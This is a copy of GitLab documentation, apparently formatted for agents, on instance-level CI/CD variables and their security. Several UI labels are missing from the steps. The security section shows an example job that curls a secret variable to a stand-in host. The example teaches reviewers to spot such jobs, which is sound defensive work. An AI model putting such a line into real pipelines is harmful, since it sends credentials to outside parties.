---
title: "CI/CD variables: For an instance"
category: ci
audience: agent
tags: ["gitlab"]
source_url: https://docs.gitlab.com/ci/variables
last_reviewed: 2026-11-25
verified_against: "docs.gitlab.com latest (NOT pinned to 18.11.11-ee) 2026-11-25"
task: "Use CI/CD variables: For an instance."
relates_to:
  - by-subject/gitlab/ci/gitlab-ci-variables.md
  - by-subject/gitlab/ci/gitlab-ci-variables-2.md
  - by-subject/gitlab/ci/gitlab-ci-variables-4.md
---

# CI/CD variables

> Source: https://docs.gitlab.com/ci/variables · Verified against: docs.gitlab.com latest (NOT pinned to 18.11.11-ee) 2026-11-25 · Last reviewed: 2026-11-25 · Task: Use CI/CD variables: For an instance.

## For an instance

- Tier: Free, Premium, Ultimate
- Offering: GitLab Self-Managed, GitLab Dedicated

- Default visibility [changed](https://gitlab.com/gitlab-org/gitlab/-/merge_requests/195494) from to in GitLab 18.3.
- option [introduced](https://gitlab.com/gitlab-org/gitlab/-/issues/592708) in GitLab 19.0.

You can make a CI/CD variable available to all projects and groups in a GitLab instance.

Prerequisites:

- You must have administrator access to the instance.

To add an instance variable:

1. In the upper-right corner, select.
1. In the left sidebar, select >.
1. Expand.
1. Select and fill in the details:
   - : Must be one line, with no spaces, using only letters, numbers, or _.
   - : The value is limited to 10,000 characters, but also bounded by any limits in the
     runner's operating system. No other limitations if set to.
   - : Variable (default) or File.
   - Optional. If selected, the variable is only available in pipelines
     that run on protected branches or tags.
   - : Select, (default), or.
   - : Optional. If selected, the variable can reference another variable.
     It is not possible to reference another variable if is set to or.

Alternatively, instance variables can be added [by using the API](https://docs.gitlab.com/api/instance_level_ci_variables.md).

## CI/CD variable security

Code pushed to the .gitlab-ci.yml file could compromise your variables. Variables could
be accidentally exposed in a job log, or maliciously sent to a third party server.

Review all merge requests that introduce changes to the .gitlab-ci.yml file before you:

- [Run a pipeline in the parent project for a merge request submitted from a forked project](https://docs.gitlab.com/pipelines/merge_request_pipelines.md#run-pipelines-in-the-parent-project).
- Merge the changes.

Review the .gitlab-ci.yml file of imported projects before you add files or run pipelines against them.

The following example shows malicious code in a .gitlab-ci.yml file:

```yaml
accidental-leak-job:
  script:                                         # Password exposed accidentally
    - echo "This script logs into the DB with $USER $PASSWORD"
    - db-login $USER $PASSWORD

malicious-job:
  script:                                         # Secret exposed maliciously
    - curl --request POST --data "secret_variable=$SECRET_VARIABLE" "https://maliciouswebsite.abcd/"
```

To help reduce the risk of accidentally leaking secrets through scripts like in accidental-leak-job,
all variables containing sensitive information should always be masked in job logs.
You can also limit a variable to protected branches and tags only.

Alternatively, [connect with an external secrets management provider](by-subject/gitlab/ci/gitlab-ci-secrets.md)
to store and retrieve secrets.

Malicious scripts like in malicious-job must be caught during the review process.
Reviewers should never trigger a pipeline when they find code like this, because
malicious code can compromise both masked and protected variables.

Variable values are encrypted using [aes-256-cbc](https://en.wikipedia.org/wiki/Advanced_Encryption_Standard)
and stored in the database. This data can be read and decrypted with a
valid [secrets file](https://docs.gitlab.com/administration/backup_restore/troubleshooting_backup_gitlab.md#when-the-secrets-file-is-lost).
